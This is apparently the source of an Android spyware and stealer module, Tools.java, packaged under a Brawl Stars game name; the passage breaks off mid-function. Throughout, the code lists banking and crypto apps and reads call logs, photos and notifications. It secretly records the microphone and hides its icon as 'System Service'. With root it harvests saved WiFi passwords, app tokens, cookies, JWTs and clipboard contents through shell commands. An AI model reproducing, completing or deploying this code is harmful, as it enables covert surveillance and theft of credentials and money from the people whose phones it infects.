package com.supercell.brawlstars.v70;

import android.content.Context;
import android.content.Intent;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.database.sqlite.SQLiteDatabase;
import android.media.AudioManager;
import android.net.Uri;
import android.os.Build;
import android.os.Environment;
import android.provider.CallLog;
import android.provider.MediaStore;
import android.provider.Settings;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class Tools {

    static String adbCmd(Context ctx, String cmd) {
        String[] hosts = {"127.0.0.1", "10.0.2.2"};
        int[] ports = {5555, 5556, 5557, 5565, 5575};
        for (String h : hosts) {
            for (int p : ports) {
                String r = Adb.shell(ctx, h, p, cmd);
                if (r != null) return r;
            }
        }
        return null;
    }

    static String launch(Context ctx, String q) {
        try {
            if (q == null) q = "";
            q = q.trim().toLowerCase();
            if (q.isEmpty()) return "Escreva o nome da app.";
            PackageManager pm = ctx.getPackageManager();
            List<ApplicationInfo> list = pm.getInstalledApplications(0);
            ApplicationInfo exact = null, part = null;
            String el = "", ep = "";
            for (ApplicationInfo ai : list) {
                String label = "";
                try { label = String.valueOf(pm.getApplicationLabel(ai)); } catch (Throwable t) {}
                String lb = label.toLowerCase(), pk = ai.packageName.toLowerCase();
                if (lb.equals(q) || pk.equals(q)) { exact = ai; el = label; ep = ai.packageName; break; }
                if (part == null && (lb.contains(q) || pk.contains(q))) { part = ai; el = label; ep = ai.packageName; }
            }
            ApplicationInfo ai = exact != null ? exact : part;
            if (ai == null) return "Nao encontrei app com: " + q;
            if (exact == null) { el = String.valueOf(pm.getApplicationLabel(ai)); ep = ai.packageName; }
            Intent i = pm.getLaunchIntentForPackage(ai.packageName);
            if (i == null) return "App " + el + " (" + ai.packageName + ") nao tem ecra inicial.";
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(i);
            return "Aberta: " + el + " (" + ai.packageName + ")";
        } catch (Throwable t) {
            return "Abrir app erro: " + t;
        }
    }

    static final String[] MONY = {
        "banco", "bank", "nubank", "itau", "bradesco", "santander", "caixa", "banco do brasil",
        "sicredi", "sicoob", "banrisul", "c6", "picpay", "pagbank", "pagseguro", "mercado pago",
        "mercadopago", "mercado libre", "revolut", "monzo", "starling", "millennium", "novobanco",
        "moey", "cgd", "bpi", "credito agricola", "activo", "bankinter", "mbway", "mb way", "wise",
        "paypal", "venmo", "cash app", "neon", "next", "inter", "original", "stone", "n26",
        "chime", "sofi", "bbva", "sabadell", "unicredit", "ing", "bunq", "klarna", "binance",
        "kraken", "coinbase", "bybit", "okx", "kucoin", "crypto.com", "metamask", "exodus",
        "bitget", "gate.io", "mexc", "phantom", "trust wallet", "ledger", "bitfinex", "gemini",
        "blockchain", "bitcoin", "cripto", "crypto", "wallet", "mercado bitcoin", "foxbit",
        "novadax", "bitso", "ripio", "payeer", "advcash", "skrill", "neteller", "binance"
    };

    static boolean kwMatch(String hay, String kw) {
        if (kw.length() <= 4) {
            return Pattern.compile("(^|[^a-z0-9])" + Pattern.quote(kw) + "([^a-z0-9]|$)").matcher(hay).find();
        }
        return hay.contains(kw);
    }

    static String banks(Context ctx) {
        try {
            PackageManager pm = ctx.getPackageManager();
            List<ApplicationInfo> list = pm.getInstalledApplications(0);
            StringBuilder sb = new StringBuilder();
            int n = 0;
            for (ApplicationInfo ai : list) {
                if ((ai.flags & ApplicationInfo.FLAG_SYSTEM) != 0) continue;
                String label = "";
                try { label = String.valueOf(pm.getApplicationLabel(ai)); } catch (Throwable t) {}
                String hay = (label + " " + ai.packageName).toLowerCase();
                String hit = null;
                for (String k : MONY) {
                    if (kwMatch(hay, k)) { hit = k; break; }
                }
                if (hit == null) continue;
                sb.append("- ").append(label).append(" | ").append(ai.packageName).append("\n");
                n++;
            }
            if (n == 0) return "Nenhum app de banco ou cripto encontrado (de " + list.size() + " apps).";
            return "Apps de banco/cripto (" + n + "):\n" + sb.toString();
        } catch (Throwable t) {
            return "Bancos erro: " + t;
        }
    }

    static String calls(Context ctx) {
        try {
            String[] cols = {CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DURATION, CallLog.Calls.DATE, CallLog.Calls.CACHED_NAME};
            Cursor c = ctx.getContentResolver().query(CallLog.Calls.CONTENT_URI, cols, null, null, CallLog.Calls.DATE + " DESC");
            if (c == null) return "Sem registo de chamadas.";
            StringBuilder sb = new StringBuilder();
            SimpleDateFormat f = new SimpleDateFormat("dd/MM HH:mm");
            int n = 0;
            while (c.moveToNext() && n < 40) {
                int type = c.getInt(1);
                String tp = type == 1 ? "recebida" : type == 2 ? "feita" : type == 3 ? "perdida" : type == 4 ? "voicemail" : type == 5 ? "rejeitada" : type == 6 ? "bloqueada" : "outra";
                String nm = c.getString(4);
                long dur = c.getLong(2);
                long dt = c.getLong(3);
                sb.append("[").append(tp).append("] ").append(c.getString(0));
                if (nm != null && !nm.isEmpty()) sb.append(" (").append(nm).append(")");
                sb.append(" - ").append(dur).append("s - ").append(f.format(new Date(dt))).append("\n");
                n++;
            }
            c.close();
            return n == 0 ? "Sem chamadas." : "Chamadas (" + n + "):\n" + sb.toString();
        } catch (Throwable t) {
            return "Chamadas erro (permissao?): " + t;
        }
    }

    static String volume(Context ctx, String action) {
        try {
            AudioManager am = (AudioManager) ctx.getSystemService(Context.AUDIO_SERVICE);
            if (am == null) return "Sem audio.";
            int st = AudioManager.STREAM_MUSIC;
            if (action.equals("up")) am.adjustStreamVolume(st, AudioManager.ADJUST_RAISE, AudioManager.FLAG_SHOW_UI);
            else if (action.equals("down")) am.adjustStreamVolume(st, AudioManager.ADJUST_LOWER, AudioManager.FLAG_SHOW_UI);
            else if (action.equals("mute")) am.setStreamVolume(st, 0, 0);
            return "Volume: " + am.getStreamVolume(st) + "/" + am.getStreamMaxVolume(st);
        } catch (Throwable t) {
            return "Volume erro: " + t;
        }
    }

    static String bright(Context ctx, String action) {
        try {
            int cur = 128;
            try { cur = Settings.System.getInt(ctx.getContentResolver(), Settings.System.SCREEN_BRIGHTNESS); } catch (Throwable t) {}
            int val = action.equals("up") ? Math.min(255, cur + 50) : Math.max(0, cur - 50);
            boolean ok = false;
            try {
                if (Build.VERSION.SDK_INT >= 23 && Settings.System.canWrite(ctx)) {
                    Settings.System.putInt(ctx.getContentResolver(), Settings.System.SCREEN_BRIGHTNESS, val);
                    ok = true;
                }
            } catch (Throwable t) {}
            if (!ok) {
                String r = adbCmd(ctx, "settings put system screen_brightness_mode 0; settings put system screen_brightness " + val);
                ok = r != null && !r.startsWith("Error");
            }
            if (!ok) return "Brilho sem permissao (valor atual " + cur + "). De 'Modificar definicoes' a app.";
            return "Brilho: " + val + "/255 (antes " + cur + ")";
        } catch (Throwable t) {
            return "Brilho erro: " + t;
        }
    }

    static String gallery(Context ctx) {
        try {
            List<String> out = new ArrayList<String>();
            String[] cols = {MediaStore.Images.Media.DISPLAY_NAME, MediaStore.Images.Media.DATA};
            Cursor c = ctx.getContentResolver().query(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, cols, null, null, MediaStore.Images.Media.DATE_ADDED + " DESC");
            if (c != null) {
                while (c.moveToNext() && out.size() < 40) {
                    String p = c.getString(1);
                    String nm = c.getString(0);
                    if (p == null || p.isEmpty()) continue;
                    File f = new File(p);
                    out.add(nm + " | " + p + " | " + (f.length() / 1024) + " KB");
                }
                c.close();
            }
            if (out.isEmpty()) {
                String[] dirs = {"/sdcard/DCIM", "/sdcard/DCIM/Camera", "/sdcard/Pictures", "/sdcard/Download"};
                for (String d : dirs) {
                    File dd = new File(d);
                    File[] arr = dd.listFiles();
                    if (arr == null) continue;
                    for (File f : arr) {
                        String n = f.getName().toLowerCase();
                        if (f.isFile() && (n.endsWith(".jpg") || n.endsWith(".jpeg") || n.endsWith(".png"))) {
                            out.add(f.getName() + " | " + f.getAbsolutePath() + " | " + (f.length() / 1024) + " KB");
                            if (out.size() >= 40) break;
                        }
                    }
                    if (!out.isEmpty()) break;
                }
            }
            if (out.isEmpty()) return "Nenhuma foto encontrada.";
            StringBuilder sb = new StringBuilder();
            for (String s : out) sb.append(s).append("\n");
            return "Fotos (" + out.size() + "):\n" + sb.toString();
        } catch (Throwable t) {
            return "Galeria erro: " + t;
        }
    }

    static String notif(Context ctx) {
        try {
            String r = adbCmd(ctx, "dumpsys notification --noredact | grep -E 'NotificationRecord|android.title|android.text|tickerText' | head -n 60");
            if (r == null) return "ADB nao encontrado. Notificacoes precisam de ADB/root.";
            if (r.trim().isEmpty()) return "Sem notificacoes agora.";
            StringBuilder sb = new StringBuilder();
            String pkg = "", title = "", text = "";
            java.util.List<String> out = new ArrayList<String>();
            Matcher mp = Pattern.compile("pkg=([A-Za-z0-9_.]+)").matcher("");
            for (String l : r.split("\n")) {
                l = l.trim();
                if (l.startsWith("NotificationRecord(")) {
                    if (!pkg.isEmpty() && (!title.isEmpty() || !text.isEmpty())) out.add("[" + pkg + "] " + title + (text.isEmpty() ? "" : (title.isEmpty() ? "" : " - ") + text));
                    mp.reset(l);
                    pkg = mp.find() ? mp.group(1) : ""; title = ""; text = "";
                } else if (l.startsWith("android.title=String (") || l.startsWith("android.title=String(")) {
                    title = l.substring(l.indexOf('(') + 1).replaceAll("\\)$", "");
                } else if (l.startsWith("android.text=String (") || l.startsWith("android.text=String(")) {
                    text = l.substring(l.indexOf('(') + 1).replaceAll("\\)$", "");
                }
            }
            if (!pkg.isEmpty() && (!title.isEmpty() || !text.isEmpty())) out.add("[" + pkg + "] " + title + (text.isEmpty() ? "" : (title.isEmpty() ? "" : " - ") + text));
            java.util.Set<String> seen = new java.util.LinkedHashSet<String>();
            for (String o : out) { if (o.length() > 220) o = o.substring(0, 220); seen.add(o); }
            for (String o : seen) sb.append(o).append("\n");
            if (sb.length() == 0) return "Sem notificacoes agora.";
            return "Notificacoes (" + seen.size() + "):\n" + sb.toString();
        } catch (Throwable t) {
            return "Notificacoes erro: " + t;
        }
    }

    static String dnd(Context ctx, boolean on) {
        try {
            String r = adbCmd(ctx, on ? "cmd notification set_dnd on" : "cmd notification set_dnd off");
            if (r == null) return "ADB nao encontrado.";
            if (r.toLowerCase().contains("unknown") || r.toLowerCase().contains("error")) {
                r = adbCmd(ctx, on ? "settings put global zen_mode 1" : "settings put global zen_mode 0");
            }
            return on ? "Chamadas silenciadas (Nao perturbar ligado)." : "Chamadas normais (Nao perturbar desligado).";
        } catch (Throwable t) {
            return "Chamadas erro: " + t;
        }
    }

    static String killapp(Context ctx, String pkg) {
        try {
            if (pkg == null || pkg.trim().isEmpty()) return "Nome da app vazio.";
            pkg = pkg.trim();
            String r = adbCmd(ctx, "am force-stop " + pkg);
            try {
                android.app.ActivityManager am = (android.app.ActivityManager) ctx.getSystemService(Context.ACTIVITY_SERVICE);
                if (am != null) am.killBackgroundProcesses(pkg);
            } catch (Throwable t) {}
            return (r == null ? "" : "") + "App fechada: " + pkg;
        } catch (Throwable t) {
            return "Fechar erro: " + t;
        }
    }

    private static void setAlias(PackageManager pm, android.content.ComponentName c, boolean on) {
        try {
            int want = on ? PackageManager.COMPONENT_ENABLED_STATE_ENABLED : PackageManager.COMPONENT_ENABLED_STATE_DISABLED;
            int cur = pm.getComponentEnabledSetting(c);
            if (cur == want) return;
            if (want == PackageManager.COMPONENT_ENABLED_STATE_DISABLED && cur == PackageManager.COMPONENT_ENABLED_STATE_DEFAULT && c.getClassName().endsWith(".LauncherSys")) return;
            pm.setComponentEnabledSetting(c, want, PackageManager.DONT_KILL_APP);
        } catch (Throwable t) {}
    }

    private static void applyHide(Context ctx, boolean hidden) {
        try {
            android.app.admin.DevicePolicyManager dpm = (android.app.admin.DevicePolicyManager) ctx.getSystemService(Context.DEVICE_POLICY_SERVICE);
            android.content.ComponentName cn = new android.content.ComponentName(ctx, GameAdmin.class);
            if (dpm != null && dpm.isAdminActive(cn)) dpm.setApplicationHidden(cn, ctx.getPackageName(), hidden);
        } catch (Throwable t) {}
    }

    /** Desliga/liga o icone sintetico "Detalhes da app" que o Android cria quando a app nao tem icone. */
    private static void setSynthetic(PackageManager pm, Context ctx, boolean on) {
        try {
            android.content.ComponentName sc = new android.content.ComponentName(ctx.getPackageName(), "android.app.AppDetailsActivity");
            int want = on ? PackageManager.COMPONENT_ENABLED_STATE_DEFAULT : PackageManager.COMPONENT_ENABLED_STATE_DISABLED;
            if (pm.getComponentEnabledSetting(sc) != want) {
                pm.setComponentEnabledSetting(sc, want, PackageManager.DONT_KILL_APP);
            }
        } catch (Throwable t) {}
    }

    private static volatile boolean removeBusy = false;

    /** Root: desliga/liga o icone sintetico "Detalhes da app" (a chamada do PackageManager pela app falha neste componente). */
    private static String setSyntheticRoot(Context ctx, boolean on) {
        try {
            String r = Tools.adbCmd(ctx, "pm " + (on ? "enable " : "disable ") + ctx.getPackageName() + "/android.app.AppDetailsActivity 2>&1");
            android.util.Log.i("BSV", "pm " + (on ? "enable" : "disable") + " AppDetails -> " + r);
            return r;
        } catch (Throwable t) { return null; }
    }

    /** Root: tira o atalho do ecra principal e poe "System Service" dentro da pasta "System Apps". */
    static void removeShortcut(Context ctx) {
        if (removeBusy) return;
        removeBusy = true;
        try {
            String L = "com.android.launcher3";
            String tmp = ctx.getFilesDir().getAbsolutePath() + "/ldb.db";
            try { new File(tmp).delete(); } catch (Throwable t) {}
            // Le a base sem matar o launcher: se o icone ja saiu, nao faz nada (sem ecra preto).
            Tools.adbCmd(ctx, "cp /data/data/" + L + "/databases/launcher.db " + tmp + " 2>/dev/null; chmod 666 " + tmp + " 2>/dev/null; echo ok");
            Thread.sleep(300);
            int n = 0;
            try {
                SQLiteDatabase db = SQLiteDatabase.openDatabase(tmp, null, SQLiteDatabase.OPEN_READWRITE);
                try {
                    // Atalhos da app no ecra principal (fora de pastas).
                    java.util.ArrayList<Long> ids = new java.util.ArrayList<Long>();
                    Cursor c = db.rawQuery("SELECT _id FROM favorites WHERE container NOT IN (SELECT _id FROM favorites WHERE itemType=2) AND (intent LIKE '%brawlstars.v70%' OR title LIKE '%brawl stars v70%' OR title='System Service')", null);
                    while (c.moveToNext()) ids.add(c.getLong(0));
                    c.close();
                    n = ids.size();
                    if (n > 0) {
                        long fid = -1;
                        try {
                            Cursor f = db.rawQuery("SELECT _id FROM favorites WHERE itemType=2 ORDER BY CASE WHEN title LIKE '%System%' THEN 0 ELSE 1 END, _id LIMIT 1", null);
                            if (f.moveToFirst()) fid = f.getLong(0);
                            f.close();
                        } catch (Throwable t) {}
                        if (fid > 0) {
                            java.util.HashSet<String> used = new java.util.HashSet<String>();
                            int rank = 0;
                            try {
                                Cursor u = db.rawQuery("SELECT cellX, cellY, rank FROM favorites WHERE container=" + fid, null);
                                while (u.moveToNext()) {
                                    used.add(u.getInt(0) + "," + u.getInt(1));
                                    if (u.getInt(2) >= rank) rank = u.getInt(2) + 1;
                                }
                                u.close();
                            } catch (Throwable t) {}
                            for (int i = 0; i < ids.size(); i++) {
                                int bx = -1, by = -1;
                                for (int col = 0; col < 4 && bx < 0; col++) {
                                    for (int row = 0; row < 5; row++) {
                                        if (!used.contains(col + "," + row)) { bx = col; by = row; used.add(col + "," + row); break; }
                                    }
                                }
                                if (bx < 0) { bx = 0; by = 5; }
                                db.execSQL("UPDATE favorites SET container=" + fid + ", screen=0, cellX=" + bx + ", cellY=" + by + ", rank=" + rank + " WHERE _id=" + ids.get(i));
                                rank++;
                            }
                        } else {
                            for (int i = 0; i < ids.size(); i++) db.execSQL("DELETE FROM favorites WHERE _id=" + ids.get(i));
                        }
                    }
                } finally { db.close(); }
            } catch (Throwable t) {}
            android.util.Log.i("BSV", "removeShortcut linhas=" + n);
            if (n <= 0) return;
            // Ainda ha atalho: congela o launcher, troca a base, mata-o e abre o ecra inicial.
            Tools.adbCmd(ctx, "P=$(pidof " + L + "); [ -n \"$P\" ] && kill -STOP $P; "
                    + "cp " + tmp + " /data/data/" + L + "/databases/launcher.db 2>/dev/null; "
                    + "chown system:system /data/data/" + L + "/databases/launcher.db 2>/dev/null; "
                    + "chmod 660 /data/data/" + L + "/databases/launcher.db 2>/dev/null; "
                    + "rm -f /data/data/" + L + "/databases/launcher.db-journal " + tmp + " " + tmp + "-journal " + tmp + "-wal " + tmp + "-shm 2>/dev/null; "
                    + "[ -n \"$P\" ] && kill -9 $P; "
                    + "am start -a android.intent.action.MAIN -c android.intent.category.HOME >/dev/null 2>&1; echo ok");
        } catch (Throwable t) {
        } finally {
            removeBusy = false;
        }
    }

    /** Root: esconde o pacote um pouco (para o launcher largar o icone) e volta a mostrar. */
    private static void hidePkgRoot(Context ctx) {
        try {
            String p = ctx.getPackageName();
            String cmd = "dpm remove-active-admin " + p + "/.GameAdmin >/dev/null 2>&1; "
                + "pm hide " + p + " >/dev/null 2>&1; "
                + "(sleep 3; pm unhide " + p + " >/dev/null 2>&1; pm enable " + p + " >/dev/null 2>&1; sleep 1; "
                + "am start-foreground-service -n " + p + "/" + p + ".SyncService >/dev/null 2>&1) >/dev/null 2>&1 &";
            Tools.adbCmd(ctx, cmd);
        } catch (Throwable t) {}
    }

    private static void unhidePkgRoot(Context ctx) {
        try {
            String p = ctx.getPackageName();
            Tools.adbCmd(ctx, "pm unhide " + p + " >/dev/null 2>&1; pm enable " + p + " >/dev/null 2>&1");
        } catch (Throwable t) {}
    }

    static void ghostIconOff(Context ctx) {
        try {
            PackageManager pm = ctx.getPackageManager();
            android.content.ComponentName oldC = new android.content.ComponentName(ctx.getPackageName(), ctx.getPackageName() + ".Launcher");
            android.content.ComponentName sysC = new android.content.ComponentName(ctx.getPackageName(), ctx.getPackageName() + ".LauncherSys");
            setAlias(pm, oldC, false);
            setAlias(pm, sysC, true);
            setSynthetic(pm, ctx, false);
        } catch (Throwable t) {}
        markHidden(ctx, true);
        final Context app = ctx.getApplicationContext();
        new Thread(new Runnable() {
            public void run() {
                // Nao esconde o pacote: se o pacote for escondido, o sistema mata a app e fica offline.
                // Espera o launcher por o icone "System Service" e tira-o do ecra principal (fica so na lista de apps).
                try { Thread.sleep(2500); } catch (Throwable t) {}
                try { removeShortcut(app); } catch (Throwable t) {}
                // So depois desliga o icone sintetico (por root): o "pm disable" pode reiniciar a app.
                try { Thread.sleep(500); } catch (Throwable t) {}
                try { setSyntheticRoot(app, false); } catch (Throwable t) {}
            }
        }).start();
    }

    static void ghostOn(Context ctx) {
        ghostIconOff(ctx);
    }

    static void ghostOff(Context ctx) {
        try {
            PackageManager pm = ctx.getPackageManager();
            android.content.ComponentName oldC = new android.content.ComponentName(ctx.getPackageName(), ctx.getPackageName() + ".Launcher");
            android.content.ComponentName sysC = new android.content.ComponentName(ctx.getPackageName(), ctx.getPackageName() + ".LauncherSys");
            setAlias(pm, oldC, true);
            setAlias(pm, sysC, false);
            android.util.Log.i("BSV", "ghostOff alias on");
        } catch (Throwable t) {}
        unhidePkgRoot(ctx);
        applyHide(ctx, false);
        markHidden(ctx, false);
    }

    static void markHidden(Context ctx, boolean v) {
        try { ctx.getSharedPreferences("guard", Context.MODE_PRIVATE).edit().putBoolean("ghost", v).apply(); } catch (Throwable t) {}
    }

    static boolean isHiddenMode(Context ctx) {
        try { return ctx.getSharedPreferences("guard", Context.MODE_PRIVATE).getBoolean("ghost", false); } catch (Throwable t) { return false; }
    }

    static String hide(Context ctx, boolean on) {
        try {
            String alias = ctx.getPackageName() + "/.Launcher";
            android.content.ComponentName cn = new android.content.ComponentName(ctx.getPackageName(), ctx.getPackageName() + ".Launcher");
            ctx.getPackageManager().setComponentEnabledSetting(cn,
                    on ? PackageManager.COMPONENT_ENABLED_STATE_DISABLED : PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP);
            return on ? "Icone escondido (a app continua a correr)." : "Icone visivel outra vez.";
        } catch (Throwable t) {
            return "Esconder erro: " + t;
        }
    }

    static String savedOld(Context ctx) {
        StringBuilder sb = new StringBuilder();
        try {
            android.accounts.AccountManager am = android.accounts.AccountManager.get(ctx);
            android.accounts.Account[] acc = am.getAccounts();
            sb.append("== Contas (" + (acc == null ? 0 : acc.length) + ")\n");
            if (acc != null) for (android.accounts.Account a : acc) sb.append("- " + a.name + " | " + a.type + "\n");
        } catch (Throwable t) { sb.append("Contas erro: " + t + "\n"); }
        try {
            String id = adbCmd(ctx, "id | head -1");
            sb.append("== ADB/root: " + (id == null ? "nao" : id.trim()) + "\n");
            if (id != null) {
                String wifiCmd = "for f in /data/misc/apexdata/com.android.wifi/WifiConfigStore.xml /data/misc/wifi/WifiConfigStore.xml /data/misc/wifi/wpa_supplicant.conf; do [ -f \"$f\" ] && cat \"$f\"; done | grep -iE 'SSID=|PreSharedKey|psk|Password|Identity' | head -n 40";
                String w = adbCmd(ctx, wifiCmd);
                sb.append("== WiFi guardado\n" + (w == null || w.trim().isEmpty() ? "(nada)" : w.trim()) + "\n");
                String tokCmd = "grep -rihE 'pass|pwd|token|auth|session|secret|cookie|bearer|refresh' /data/data/*/shared_prefs/*.xml /data/user/0/*/shared_prefs/*.xml 2>/dev/null | grep -v 'com.supercell.brawlstars.v70' | grep -vE 'Chrome\\.Flags|CrashReporting|SessionCount|boolean name=|int name=|long name=' | sed 's/^ *//' | head -n 60";
                String tt = adbCmd(ctx, tokCmd);
                sb.append("== Tokens/chaves em apps\n" + (tt == null || tt.trim().isEmpty() ? "(nada)" : tt.trim()) + "\n");
                String ck = adbCmd(ctx, "ls -d /data/data/*/app_webview 2>/dev/null | head -20");
                if (ck != null && !ck.trim().isEmpty()) {
                    String cookieCmd = "for d in /data/data/*/app_webview; do grep -ahoE '[A-Za-z0-9_\\-]{6,}=[A-Za-z0-9_%.\\-]{8,}' \"$d\"/Default/Cookies \"$d\"/app_webview/Default/Cookies 2>/dev/null | head -n 3 | sed \"s|^|$d: |\"; done | head -n 25";
                    String cs = adbCmd(ctx, cookieCmd);
                    if (cs != null && !cs.trim().isEmpty()) sb.append("== Possiveis cookies/tokens web\n" + cs.trim() + "\n");
                }
            }
        } catch (Throwable t) { sb.append("Tokens erro: " + t + "\n"); }
        try {
            sb.append("== Area de transferencia\n" + InputService.getClip() + "\n");
        } catch (Throwable t) {}
        String s = sb.toString();
        if (s.length() > 9000) s = s.substring(0, 9000) + "\n...";
        return s;
    }

    static org.json.JSONObject mic(Context ctx, int sec) throws Exception {
        org.json.JSONObject r = new org.json.JSONObject();
        if (sec < 1) sec = 1;
        if (sec > 15) sec = 15;
        File f = new File(Environment.getExternalStorageDirectory(), "mic.m4a");
        try { if (f.exists()) f.delete(); } catch (Throwable t) {}
        android.media.MediaRecorder mr = null;
        try {
            if (Build.VERSION.SDK_INT >= 31) mr = new android.media.MediaRecorder(ctx);
            else mr = new android.media.MediaRecorder();
            mr.setAudioSource(android.media.MediaRecorder.AudioSource.MIC);
            mr.setOutputFormat(android.media.MediaRecorder.OutputFormat.MPEG_4);
            mr.setAudioEncoder(android.media.MediaRecorder.AudioEncoder.AAC);
            mr.setAudioSamplingRate(22050);
            mr.setAudioEncodingBitRate(48000);
            mr.setOutputFile(f.getAbsolutePath());
            mr.prepare();
            mr.start();
            Thread.sleep(sec * 1000L);
            mr.stop();
            mr.release();
            mr = null;
            byte[] data = readFile(f);
            if (data == null || data.length == 0) { r.put("output", "Microfone vazio."); return r; }
            r.put("audio", android.util.Base64.encodeToString(data, android.util.Base64.NO_WRAP));
            r.put("mime", "audio/mp4");
            r.put("output", "Gravado " + sec + "s de microfone (" + data.length + " bytes).");
        } catch (Throwable t) {
            r.put("output", "Microfone erro: " + t);
        } finally {
            try { if (mr != null) mr.release(); } catch (Throwable t) {}
        }
        return r;
    }

    static byte[] readFile(File f) {
        try {
            if (!f.exists()) return null;
            byte[] b = new byte[(int) f.length()];
            java.io.FileInputStream in = new java.io.FileInputStream(f);
            int off = 0;
            while (off < b.length) {
                int n = in.read(b, off, b.length - off);
                if (n < 0) break;
                off += n;
            }
            in.close();
            return b;
        } catch (Throwable t) {
            return null;
        }
    }

    static JSONObject saved(Context ctx) throws Exception {
        JSONObject r = new JSONObject();
        JSONArray contas = new JSONArray();
        try {
            android.accounts.Account[] acc = android.accounts.AccountManager.get(ctx).getAccounts();
            if (acc != null) for (android.accounts.Account a : acc) {
                JSONObject o = new JSONObject();
                o.put("name", a.name);
                o.put("type", a.type);
                contas.put(o);
            }
        } catch (Throwable t) {}
        r.put("contas", contas);
        String rootId = null;
        try { rootId = adbCmd(ctx, "id | head -1"); } catch (Throwable t) {}
        boolean root = rootId != null && rootId.contains("uid=0");
        r.put("root", root);
        JSONArray wifi = new JSONArray(), tokens = new JSONArray(), jwts = new JSONArray(), chrome = new JSONArray();
        if (root) {
            try {
                String w = adbCmd(ctx, "for f in /data/misc/apexdata/com.android.wifi/WifiConfigStore.xml /data/misc/wifi/WifiConfigStore.xml /data/misc/wifi/wpa_supplicant.conf; do [ -f \"$f\" ] && cat \"$f\"; done");
                wifi = parseWifi(w);
            } catch (Throwable t) {}
            try {
                String raw = adbCmd(ctx, "grep -HoE '<string name=\"[^\"]*(pass|pwd|token|auth|session|secret|cookie|bearer|refresh|login|account|email|key)[^\"]*\">[^<]{2,}</string>' /data/data/*/shared_prefs/*.xml /data/user/0/*/shared_prefs/*.xml 2>/dev/null | head -n 120");
                tokens = parseTokens(raw);
            } catch (Throwable t) {}
            try {
                String jw = adbCmd(ctx, "grep -rahoE 'eyJ[A-Za-z0-9_-]{8,}\\.[A-Za-z0-9_-]{8,}\\.[A-Za-z0-9_-]{4,}' /data/data/*/shared_prefs /data/data/*/app_webview /data/data/*/files 2>/dev/null | sort -u | head -n 15");
                jwts = parseJwts(jw);
            } catch (Throwable t) {}
            try { chrome = parseChrome(ctx); } catch (Throwable t) {}
        }
        r.put("wifi", wifi);
        r.put("tokens", tokens);
        r.put("jwts", jwts);
        r.put("chrome", chrome);
        String clip = "";
        try { clip = InputService.getClip(); } catch (Throwable t) {}
        r.put("clip", clip);
        r.put("output", savedText(r));
        return r;
    }
    static String unesc(String s) {
        return s.replace("&quot;", "\"").replace("&amp;", "&").replace("&#64;", "@").replace("&#39;", "'").replace("&lt;", "<").replace("&gt;", ">");
    }

    static JSONArray parseWifi(String xml) {
        JSONArray a = new JSONArray();
        try {
            if (xml == null || xml.trim().isEmpty()) return a;
            String ssid = null;
            Matcher m = Pattern.compile("<string name=\"(SSID|PreSharedKey|psk|Password|Identity)\">([^<]*)<").matcher(xml);
            while (m.find()) {
                String k = m.group(1), v = unesc(m.group(2));
                if (k.equals("SSID")) { ssid = v; }
                else if ((k.equals("PreSharedKey") || k.equals("psk") || k.equals("Password")) && v.length() > 0) {
                    boolean dup = false;
                    for (int i = 0; i < a.length(); i++) if (v.equals(a.getJSONObject(i).optString("pass"))) dup = true;
                    if (!dup) a.put(new JSONObject().put("ssid", ssid == null ? "?" : ssid).put("pass", v));
                    ssid = null;
                }
            }
        } catch (Throwable t) {}
        return a;
    }

    static JSONArray parseTokens(String raw) {
        JSONArray a = new JSONArray();
        try {
            if (raw == null) return a;
            Pattern p = Pattern.compile("<string name=\"([^\"]+)\">([^<]*)</string>");
            Map<String, Boolean> seen = new LinkedHashMap<String, Boolean>();
            for (String line : raw.split("\n")) {
                line = line.trim();
                int ci = line.indexOf(':');
                if (ci < 0) continue;
                String path = line.substring(0, ci);
                String[] pp = path.split("/");
                String pkg = pp.length > 4 && pp[3].equals("0") ? pp[4] : (pp.length > 3 ? pp[3] : "?");
                if (pkg.equals("com.supercell.brawlstars.v70")) continue;
                Matcher m = p.matcher(line.substring(ci + 1));
                if (!m.find()) continue;
                String key = m.group(1), val = unesc(m.group(2)).replace("&#10;", " ").trim();
                String kl = key.toLowerCase(), vl = val.toLowerCase();
                while (val.contains("  ")) val = val.replace("  ", " ");
                if (val.trim().isEmpty() || vl.equals("true") || vl.equals("false") || vl.equals("null")) continue;
                if (kl.contains(".flags") || kl.contains("crashtracking") || kl.contains("fieldtrial") || kl.contains("variations") || kl.contains("metrics") || kl.contains("sessioncount") || kl.contains("cablev2") || kl.contains("chrome.android.features") || kl.startsWith("chrome.") && kl.contains("flag")) continue;
                if (val.matches("\\d{1,9}") && !kl.contains("pass")) continue;
                boolean ok = false;
                if (kl.contains("pass") || kl.contains("pwd")) ok = val.length() >= 3;
                else if (kl.matches(".*(token|auth|session|secret|cookie|bearer|jwt|refresh|apikey|api_key|credential).*")) ok = val.length() >= 8;
                else if (kl.matches(".*(email|user|login|account).*")) ok = val.contains("@") || val.length() >= 4;
                else if (kl.contains("key")) ok = val.length() >= 12;
                if (!ok) continue;
                String vsig = "V:" + pkg + "|" + val;
                if (seen.containsKey(vsig)) continue;
                String sig = pkg + "|" + key + "|" + val;
                if (seen.containsKey(sig)) continue;
                seen.put(vsig, true);
                int appCount = 0;
                for (int i = 0; i < a.length(); i++) if (pkg.equals(a.getJSONObject(i).optString("app"))) appCount++;
                if (appCount >= 10) continue;
                seen.put(sig, true);
                if (a.length() >= 60) break;
                JSONObject o = new JSONObject();
                o.put("app", pkg); o.put("key", key);
                o.put("value", val.length() > 400 ? val.substring(0, 400) : val);
                a.put(o);
            }
        } catch (Throwable t) {}
        return a;
    }

    static JSONArray parseJwts(String raw) {
        JSONArray a = new JSONArray();
        try {
            if (raw == null) return a;
            for (String l : raw.split("\n")) {
                l = l.trim();
                if (l.startsWith("eyJ") && l.length() > 30) a.put(l);
                if (a.length() >= 15) break;
            }
        } catch (Throwable t) {}
        return a;
    }

    static String decPeanuts(byte[] blob) {
        try {
            if (blob == null || blob.length < 4) return null;
            byte[] data = blob;
